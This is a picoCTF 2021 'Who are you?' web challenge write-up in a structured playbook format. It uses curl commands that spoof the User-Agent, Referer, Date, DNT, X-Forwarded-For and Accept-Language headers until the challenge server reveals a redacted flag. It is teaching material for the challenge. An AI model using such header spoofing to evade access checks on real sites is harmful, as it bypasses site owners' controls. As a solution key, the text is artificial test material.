# Who are you?

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3DD00952C5987450`
> Repository: Cajac/picoCTF-Writeups
> Original path: picoCTF_2021/Web_Exploitation/Who_are_you.md
> Source: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2021/Web_Exploitation/Who_are_you.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** picoCTF
**Difficulty:** medium

## Description

Challenge link: https://learn.cylabacademy.org/library/142

## Concept

Challenge link: https://learn.cylabacademy.org/library/142

## Objective

Reproduce the documented solution for Who are you? and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Challenge information
- Changing the User-agent header
- Changing the Referer header
- Changing the Date header

## Tools

curl

## Phases

### analysis: Challenge information

Challenge link: https://learn.cylabacademy.org/library/142

**Expected:** Level: Medium
Points: ??
Tags: picoCTF 2021, Web Exploitation
Meta Tags: Walkthrough, Walk-through, Write-up, Writeup
Author: MADSTACKS

Description:
Let me in. Let me iiiiiiinnnnnnnnnnnnnnnnnnnn 

http://mercury.picoctf.net:38322/

Hints:
1. It ain't much, but it's an RFC https://tools.ietf.org/html/rfc2616

### analysis: Changing the User-agent header

We have the wrong user-agent header. See section 14.43 User-Agent in the RFC. The user-agent is easiest changed with curl

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2021/Web_Exploitation/Who_are_you]
└─$  curl -s -A PicoBrowser http://mercury.picoctf.net:38322/ | grep h3
                                I don&#39;t trust users visiting from another site.
```

### analysis: Changing the Referer header

Hhm, we need to make it look as if we came from the same site. That is, change the referer header. See section 14.36 Referer in the RFC. Again, we use curl for this Still not there!

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2021/Web_Exploitation/Who_are_you]
└─$ curl -s -A PicoBrowser -e http://mercury.picoctf.net:38322/ http://mercury.picoctf.net:38322/ | grep h3
                                Sorry, this site only worked in 2018.
```

### analysis: Changing the Date header

We also need to change the Date header. See section 14.18 Date in the RFC.

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2021/Web_Exploitation/Who_are_you]
└─$ curl -s -A PicoBrowser -e http://mercury.picoctf.net:38322/ -H "Date: Mon, 1 Apr 2018 00:00:00 GMT" http://mercury.picoctf.net:38322/ | grep h3
                                I don&#39;t trust users who can be tracked.
```

### analysis: Changing the DNT header

OK, we also need to change the Do Not Track (DNT) header. More work to do...

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2021/Web_Exploitation/Who_are_you]
└─$ curl -s -A PicoBrowser -e http://mercury.picoctf.net:38322/ -H "Date: Mon, 1 Apr 2018 00:00:00 GMT" -H "DNT: 1" http://mercury.picoctf.net:38322/ | grep h3
                                This website is only for people from Sweden.
```

### analysis: Changing the XFF header

Hhm, we need to change the X-Forwarded-For (XFF) header as well. For that we need a random IP address in Sweden such as {target_ip}. Still not there!

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2021/Web_Exploitation/Who_are_you]
└─$ curl -s -A PicoBrowser -e http://mercury.picoctf.net:38322/ -H "Date: Mon, 1 Apr 2018 00:00:00 GMT" -H "DNT: 1" -H "X-Forwarded-For: {target_ip}" http://mercury.picoctf.net:38322/ | grep h3
                                You&#39;re in Sweden but you don&#39;t speak Swedish?
```

### analysis: Changing the Accept-Language header

We also need to change the Accept-Language header to be sv. See section 14.4 Accept-Language in the RFC. And there, finally, we have the flag. For additional information, please see the references below.

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2021/Web_Exploitation/Who_are_you]
└─$ curl -s -A PicoBrowser -e http://mercury.picoctf.net:38322/ -H "Date: Mon, 1 Apr 2018 00:00:00 GMT" -H "DNT: 1" -H "X-Forwarded-For: {target_ip}" -H "Accept-Language: sv" http://mercury.picoctf.net:38322/ | grep h3
                                What can I say except, you are welcome
                        <REDACTED_FLAG>
```

## Source

- Repository: `Cajac/picoCTF-Writeups`
- Path: `picoCTF_2021/Web_Exploitation/Who_are_you.md`
- Commit: `294db2d7d9e1280a11735a2e0d68c72338fec598`
- URL: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2021/Web_Exploitation/Who_are_you.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
